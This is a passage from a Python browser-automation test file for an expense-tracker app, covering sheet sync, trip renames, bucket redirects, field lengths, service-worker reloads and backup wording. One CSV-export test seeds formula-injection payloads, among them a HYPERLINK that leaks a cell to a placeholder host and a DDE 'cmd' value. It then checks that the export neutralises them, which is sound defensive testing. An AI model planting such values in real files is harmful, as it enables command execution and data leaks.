      sh = Sheet(); c, pg = phone(sh, settings={'travel117': 'kept', 'ctxAt': 0}, entries=[ent('e1', 1, 500, 'personal', 'Lunch')])
      wait_for(pg, "JSON.parse(localStorage.xt_settings).ctxAt>0", 6000)
      check('B108 the phone sends its Travel answer to the sheet', (sh.ctx or {}).get('travel117') == 'kept', sh.ctx and sh.ctx.get('travel117'))
      c.close()

    # ---------- B117: Settings › Backup › Download as a spreadsheet (CSV) has the same formula protection and BOM as the Activity export ----------
    if want('B117'):
      bad = [ent('c1', 1, 1920, 'personal', '=HYPERLINK("http://example.invalid/?"&A1,"Refund")', note='+SUM(1,2)'),
             ent('c2', 2, 250, 'personal', '@SUM(1)', person='=1+2', sub="=cmd|' /C calc'!A0"),
             ent('c3', 3, 300, 'personal', '\t=1+1'), ent('c4', 4, 500, 'personal', 'Chai at Café', note='-minus')]
      c, pg = phone(None, entries=bad)
      settings_sec(pg, 'sheet')
      pg.evaluate("()=>{const d=document.querySelector('#layer details');if(d)d.open=true}")
      with pg.expect_download() as dl: pg.evaluate("()=>document.querySelector('#layer [data-act=csv]').click()")
      raw = open(dl.value.path(), 'rb').read(); txt = raw.decode('utf-8-sig')
      import csv as _csv, io as _io
      rows = list(_csv.reader(_io.StringIO(txt)))
      risky = [v for r in rows[1:] for v in r[:17] if v[:1] in ('=', '+', '-', '@', '\t', '\r')]
      check('B117 no cell in the CSV starts like a formula', not risky, risky)
      check('B117 …it starts with a BOM, so ₹ and é come out right in Excel', raw[:3] == b'\xef\xbb\xbf', raw[:12])
      check('B117 …lines end with CRLF', b'\r\n' in raw and raw.count(b'\r\n') >= len(rows) - 1, raw.count(b'\r\n'))
      check('B117 …the text is kept (with a \' in front) and amounts stay numbers', any(r[10] == "'@SUM(1)" for r in rows) and all(r[6].replace('.', '').isdigit() for r in rows[1:]) and 'Café' in txt, [r[6] for r in rows[1:]])
      c.close()

    # ---------- B075: the editor keeps the note and title to the lengths the sheet keeps (note 400, title 80) ----------
    if want('B075'):
      sh = Sheet(); base = [ent('e1', 1, 4500, 'personal', 'Lunch')]; sh.rows['e1'] = dict(base[0])
      c, pg = phone(sh, entries=base, extra_ls={'xt_seen': ['e1']}); wait_for(pg, qempty)
      close_all(pg); tab(pg, 'activity'); pg.click('#app >> text=Lunch'); pg.wait_for_timeout(400)
      check('B075 the note box stops at 400 and the title at 80', pg.get_attribute('#f_note', 'maxlength') == '400' and pg.get_attribute('#f_title', 'maxlength') == '80', (pg.get_attribute('#f_note', 'maxlength'), pg.get_attribute('#f_title', 'maxlength')))
      long_note = ('Paid for the team lunch at Brightleaf, Rahul and Priya to settle later. ' * 11)[:759]
      pg.fill('#f_note', long_note); pg.fill('#f_title', 'Team lunch at Brightleaf with Rahul, Priya and Kabir after the Northwind review meeting')
      pg.click('#layer [data-act=save]'); pg.wait_for_timeout(500); wait_for(pg, qempty)
      e = [x for x in E(pg) if x['id'] == 'e1'][0]
      check('B075 …a pasted 759-character note is kept to 400 on the phone', len(e['note']) == 400 and e['note'] == long_note.strip()[:400], len(e['note']))
      check('B075 …the title to 80', 70 < len(e['title']) <= 80 and e['title'].startswith('Team lunch at Brightleaf'), e['title'])
      check('B075 …and the sheet has exactly what the phone has', sh.rows['e1'].get('note') == e['note'] and sh.rows['e1'].get('title') == e['title'], (len(sh.rows['e1'].get('note') or ''), len(e['note'])))
      c.close()

    # ---------- B074: an entry in a bucket the other phone deleted follows that bucket's redirect ----------
    if want('B074'):
      sh = Sheet()
      g2 = ent('g2', 2, 1500, 'gifts', 'Gift for Priya', sub='Others')
      base = [ent('e1', 1, 500, 'personal', 'Lunch'), ent('g1', 1, 800, 'gifts', 'Gift for Kabir', sub='Friends')]
      for x in base: sh.rows[x['id']] = dict(x)
      sh.rows['g1'].update(bucket='personal', sub=None)
      sh.rows['g3'] = ent('g3', 3, 700, 'gifts', 'Flowers for Asha', sub='Others')  # sent by a third phone that hadn't heard yet
      c, pg = phone(None, seed=True)
      nb = pg.evaluate('XT.STARTER_BUCKETS([])'); c.close()
      sh.buckets = [x for x in nb if x['id'] != 'gifts']
      sh.ctx = {'setupAt': 200, 'budgets': {}, 'incomeSources': ['Salary'], 'redirects': {'gifts': 'personal'}, 'trips': []}
      c, pg = phone(sh, settings={'setupAt': 100, 'ctxAt': 0}, entries=base + [g2], extra_ls={'xt_seen': ['e1', 'g1'], 'xt_queue': [{'op': 'upsert', 'id': 'g2', 'entry': g2}]})
      wait_for(pg, "JSON.parse(localStorage.xt_settings).setupAt===200", 8000); wait_for(pg, qempty, 6000); pg.wait_for_timeout(400)
      es = {x['id']: x for x in E(pg)}
      check('B074 the gifts bucket is gone on this phone', 'gifts' not in [x['id'] for x in S(pg).get('buckets') or []])
      check('B074 the entry logged offline follows the redirect to Personal', es['g2']['bucket'] == 'personal' and not es['g2'].get('sub'), (es['g2']['bucket'], es['g2'].get('sub')))
      check('B074 …so does one that came from the sheet in the deleted bucket', es['g3']['bucket'] == 'personal', es['g3']['bucket'])
      check('B074 …and the sheet gets them in Personal too', sh.rows['g2']['bucket'] == 'personal' and sh.rows['g3']['bucket'] == 'personal', (sh.rows['g2']['bucket'], sh.rows['g3']['bucket']))
      close_all(pg); tab(pg, 'home'); pg.wait_for_timeout(300)
      rows_ = pg.evaluate("[...document.querySelectorAll('#app .brow')].map(r=>r.innerText.replace(/\\n/g,' '))")
      check('B074 …and Home\'s Personal row counts them', any(r.startswith('Personal') and '₹3,500' in r for r in rows_), rows_)
      c.close()
      # a bucket the sheet uses that this phone never had, without a redirect, is left as it is
      sh = Sheet(); sh.rows['m1'] = ent('m1', 1, 900, 'mommed', 'Mom’s medicines')
      c, pg = phone(sh, entries=[ent('e1', 1, 500, 'personal', 'Lunch')], extra_ls={'xt_seen': []}); wait_for(pg, qempty, 6000); pg.wait_for_timeout(300)
      check('B074 an entry in a bucket that was never deleted keeps its bucket', [x['bucket'] for x in E(pg) if x['id'] == 'm1'] == ['mommed'], [x['bucket'] for x in E(pg)])
      c.close()

    # ---------- B073: a trip renamed or deleted on one phone is renamed or removed on the other ----------
    if want('B073'):
      goa = {'id': 't_goa', 'name': 'Goa · Nov 2026', 'country': 'India', 'currency': 'INR', 'start': '2026-11-02', 'end': '2026-11-06', 'who': 'solo', 'group': []}
      sgp = {'id': 't_sg', 'name': 'Singapore · Oct 2026', 'country': 'Singapore', 'countryId': 'sg', 'currency': 'SGD', 'start': '2026-10-02', 'end': '2026-10-06', 'who': 'solo', 'group': []}
      base = [ent('e1', '2026-11-03', 500, 'travel', 'Beach shack', trip='t_goa'), ent('s1', '2026-10-03', 900, 'travel', 'Hawker', trip='t_sg')]
      sh = Sheet()
      for x in base: sh.rows[x['id']] = dict(x)
      # phone A: rename Goa, delete Singapore keeping its expenses
      c, pg = phone(sh, settings={'setupAt': 100, 'trips': [sgp, goa]}, entries=base, extra_ls={'xt_seen': ['e1', 's1']}); wait_for(pg, qempty)
      close_all(pg); tab(pg, 'stats')
      pg.evaluate("()=>document.querySelector('#app [data-act=tripopen][data-id=t_goa]').click()"); pg.wait_for_timeout(300)
      pg.evaluate("()=>document.querySelector('[data-act=triprename]').click()"); pg.wait_for_timeout(200)
      pg.fill('#tripName', 'Goa with Rahul'); pg.click('[data-act=tripnamesave]'); pg.wait_for_timeout(300)
      close_all(pg); tab(pg, 'stats')
      pg.evaluate("()=>document.querySelector('#app [data-act=tripopen][data-id=t_sg]').click()"); pg.wait_for_timeout(300)
      pg.evaluate("()=>document.querySelector('[data-act=tripdel]').click()"); pg.wait_for_timeout(200)
      pg.evaluate("()=>document.querySelector('[data-act=tripdokeep]').click()"); pg.wait_for_timeout(300)
      wait_for(pg, "JSON.parse(localStorage.xt_settings).ctxAt>0&&JSON.parse(localStorage.xt_queue||'[]').length===0", 8000)
      check('B073 phone A sends the rename and the delete to the sheet', [t['name'] for t in (sh.ctx or {}).get('trips') or []] == ['Goa with Rahul'] and 't_sg' in ((sh.ctx or {}).get('tripsGone') or []), sh.ctx and (sh.ctx.get('trips'), sh.ctx.get('tripsGone')))
      c.close()
      # phone B still has both, with the old name
      c, pg = phone(sh, settings={'setupAt': 100, 'trips': [sgp, goa], 'ctxAt': 0}, entries=[dict(x) for x in base], extra_ls={'xt_seen': ['e1', 's1']})
      wait_for(pg, "JSON.parse(localStorage.xt_settings).ctxAt>0", 8000); pg.wait_for_timeout(300)
      st = S(pg)
      check('B073 phone B shows the new name and no Singapore trip', [(t['id'], t['name']) for t in st.get('trips') or []] == [('t_goa', 'Goa with Rahul')], st.get('trips'))
      check('B073 …the Singapore expense is untagged', [x.get('trip') for x in E(pg) if x['id'] == 's1'] == [None])
      check('B073 …and B doesn\'t send the old trips back to the sheet', [(t['id'], t['name']) for t in (sh.ctx or {}).get('trips') or []] == [('t_goa', 'Goa with Rahul')], (sh.ctx or {}).get('trips'))
      c.close()
      # a third phone restoring from the sheet gets the new name and not the deleted trip
      c, pg = fresh_restore(sh); pg.click('#layer [data-act=do_restore]'); wait_for(pg, "JSON.parse(localStorage.xt_settings||'{}').setupDone===true", 8000); pg.wait_for_timeout(300)
      check('B073 a third phone restoring the sheet gets Goa with Rahul only', [t['name'] for t in S(pg).get('trips') or []] == ['Goa with Rahul'], S(pg).get('trips'))
      c.close()

    # ---------- T06 + B122: a new worker doesn't reload the app while you type in Log › Type, an entry's editor, or first-run setup ----------
    if want('T06'):
      LOADS = "sessionStorage.__loads = String((+sessionStorage.__loads || 0) + 1)"
      fire = "navigator.serviceWorker.dispatchEvent(new Event('controllerchange'))"
      c, pg = phone(None, entries=[ent('e1', 1, 300, 'personal', 'Tea')])
      c.add_init_script(LOADS); pg.reload(); pg.wait_for_timeout(900)
      loads = lambda: int(pg.evaluate('sessionStorage.__loads'))
      if not pg.evaluate("'serviceWorker' in navigator"): print('skip T06/B122 (no service worker here)')
      else:
        close_all(pg); n0 = loads()
        pg.click('#app [data-act=capture][data-m=type]'); pg.wait_for_timeout(300)
        pg.fill('#f_amt', '250'); pg.evaluate(fire); pg.wait_for_timeout(900)
        check('T06 a new worker while Log › Type is open: no reload, 250 stays', loads() == n0 and pg.locator('#f_amt').count() == 1 and pg.input_value('#f_amt') == '250', [n0, loads()])
        pg.evaluate("(()=>{const b=document.querySelector('#layer [data-act=close]');if(b)b.click()})()"); pg.wait_for_timeout(300)
        close_all(pg); tab(pg, 'activity'); pg.click('#app >> text=Tea'); pg.wait_for_timeout(300)
        pg.fill('#f_note', 'with Priya'); pg.evaluate(fire); pg.wait_for_timeout(900)
        check('T06 …nor while editing an entry', loads() == n0 and pg.locator('#f_note').count() == 1 and pg.input_value('#f_note') == 'with Priya', [n0, loads()])
        c.close()
        # B122: the first worker taking over on a brand-new phone, while she types her name
        c, pg = phone(None, seed=False); c.add_init_script(LOADS)
        pg.evaluate('localStorage.clear()'); pg.reload(); pg.wait_for_timeout(800); n0 = loads()
        pg.fill('#su_name', 'Kabir'); pg.evaluate(fire); pg.wait_for_timeout(900)
        check('B122 the first worker taking over during setup doesn\'t reload, the name stays', loads() == n0 and pg.locator('#su_name').count() == 1 and pg.input_value('#su_name') == 'Kabir', [n0, loads()])
        c.close()
        # on Home a new worker still reloads once (L336)
        c, pg = phone(None, entries=[ent('e1', 1, 300, 'personal', 'Tea')]); c.add_init_script(LOADS); pg.reload(); pg.wait_for_timeout(900)
        close_all(pg); n0 = loads(); pg.evaluate(fire + ';' + fire); pg.wait_for_timeout(300); pg.wait_for_load_state('load'); pg.wait_for_timeout(700)
        check('T06 on Home a new worker still reloads the app once', loads() == n0 + 1, [n0, loads()])
      c.close()

    # ---------- B115: with the sheet connected, Backup doesn't say the entries live only on this phone ----------
    if want('B115'):
      sh = Sheet(); es = [ent('e%d' % i, i, 100 * i, 'personal', 'Tea %d' % i) for i in range(1, 5)]
      for x in es: sh.rows[x['id']] = dict(x)
      c, pg = phone(sh, settings={'lastBackup': None, 'unbacked': [x['id'] for x in es], 'unbackedSince': int(NOW) - 9 * 864e5, 'backupRemind': 'daily'}, entries=es, extra_ls={'xt_seen': [x['id'] for x in es]}); wait_for(pg, qempty)
      close_all(pg); tab(pg, 'home')
      home = pg.inner_text('#app'); home = home[home.find('Not backed'):][:200] if 'Not backed' in home else home[:300]
      # 1.22 (the owner's call): with the sheet connected, Home never asks for a file backup
      check('B115 with the sheet connected, Home has no backup card (and never says "live only on this phone")', pg.locator('#needsYou [data-card=backup]').count() == 0 and 'live only on this phone' not in pg.inner_text('#app'), home[:500])
      settings_sec(pg, 'sheet')
      t = pg.inner_text('#layer')
      check('B115 Settings › Backup: the sheet is your main copy; nothing says "live only on this phone"', 'live only on this phone' not in t and 'Your main copy' in t, t[:400])
      c.close()
      c, pg = phone(None, settings={'lastBackup': None, 'unbacked': ['e1'], 'unbackedSince': int(NOW) - 9 * 864e5}, entries=es[:1])
      settings_sec(pg, 'sheet')
      check('B115 without a sheet it still says "live only on this phone"', '1 entry live only on this phone' in pg.inner_text('#layer'), pg.inner_text('#layer')[:300])
      c.close()

    check('no page errors', not errs, errs)
    b.close()
finally:
  srv.terminate()
print('FAILED: ' + ', '.join(fails) if fails else 'all passed'); sys.exit(1 if fails else 0)
